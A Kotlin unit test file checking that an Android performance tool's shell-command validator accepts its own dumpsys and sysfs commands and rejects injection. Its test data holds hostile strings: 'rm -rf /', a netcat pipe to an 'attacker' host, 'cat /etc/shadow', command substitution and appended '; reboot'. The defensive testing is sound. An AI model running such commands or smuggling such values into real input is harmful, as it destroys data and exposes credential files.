package com.droidperf.system.shell

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class SafeCommandsTest {

    @Test
    fun `accepts real layer names`() {
        assertTrue(SafeCommands.isSafeLayerName("SurfaceView[com.example.game/com.example.game.MainActivity]#0"))
        assertTrue(SafeCommands.isSafeLayerName("com.example.game/com.example.game.MainActivity#0"))
    }
    @Test
    fun `rejects command injection attempts`() {
        assertFalse(SafeCommands.isSafeLayerName("foo; rm -rf /"))
        assertFalse(SafeCommands.isSafeLayerName("foo && reboot"))
        assertFalse(SafeCommands.isSafeLayerName("foo | nc attacker 1234"))
        assertFalse(SafeCommands.isSafeLayerName("foo`id`"))
        assertFalse(SafeCommands.isSafeLayerName("foo$(id)"))
        assertFalse(SafeCommands.isSafeLayerName("foo\nreboot"))
        assertFalse(SafeCommands.isSafeLayerName(""))
    }

    @Test
    fun `rejects package names with shell metacharacters`() {
        assertTrue(SafeCommands.isSafePackageName("com.example.game"))
        assertFalse(SafeCommands.isSafePackageName("com.example; reboot"))
        assertFalse(SafeCommands.isSafePackageName("com.example && id"))
    }

    @Test
    fun `rejects absurdly long names`() {
        assertFalse(SafeCommands.isSafeLayerName("a".repeat(300)))
    }

    @Test
    fun `allow-list accepts only our own commands`() {
        assertTrue(SafeCommands.isAllowedCommand(SafeCommands.SF_LAYER_LIST))
        assertTrue(SafeCommands.isAllowedCommand(SafeCommands.FOREGROUND_ACTIVITY))
        assertTrue(
            SafeCommands.isAllowedCommand(
                SafeCommands.layerLatency("SurfaceView[com.example.game/com.example.game.MainActivity]#0")
            )
        )
        assertTrue(SafeCommands.isAllowedCommand(SafeCommands.gfxInfoFramestats("com.example.game")))
        assertTrue(SafeCommands.isAllowedCommand(SafeCommands.KGSL_GPU_BUSY))
        assertTrue(SafeCommands.isAllowedCommand(SafeCommands.SF_TIMESTATS_DUMP_CLEAR))
    }

    @Test
    fun `allow-list rejects arbitrary or injected commands`() {
        assertFalse(SafeCommands.isAllowedCommand("reboot"))
        assertFalse(SafeCommands.isAllowedCommand("rm -rf /"))
        assertFalse(SafeCommands.isAllowedCommand("cat /etc/shadow"))
        assertFalse(SafeCommands.isAllowedCommand("dumpsys SurfaceFlinger --latency 'a'; reboot"))
        assertFalse(SafeCommands.isAllowedCommand("dumpsys gfxinfo 'x' framestats; id"))
        assertFalse(SafeCommands.isAllowedCommand(SafeCommands.SF_TIMESTATS_DUMP_CLEAR + "; reboot"))
        assertFalse(SafeCommands.isAllowedCommand("dumpsys SurfaceFlinger --timestats -dump; reboot"))
        assertFalse(SafeCommands.isAllowedCommand("cat /sys/class/kgsl/kgsl-3d0/gpubusy && reboot"))
    }

    @Test
    fun `batched node read is allowed only for validated sysfs paths`() {
        val ok = (0 until 48).map { "/sys/class/thermal/thermal_zone$it/temp" }
        val cmd = SafeCommands.grepNodes(ok)!!
        assertTrue(SafeCommands.isAllowedCommand(cmd))
        assertEquals(null, SafeCommands.grepNodes(ok + "/sys/class/thermal/thermal_zone48/temp"))
        assertEquals(null, SafeCommands.grepNodes(listOf("/sys/a; reboot")))
        assertEquals(null, SafeCommands.grepNodes(listOf("/data/local/tmp/x")))
        assertEquals(null, SafeCommands.grepNodes(emptyList()))
        assertFalse(SafeCommands.isAllowedCommand("grep -H . /sys/a /data/x"))
    }
}
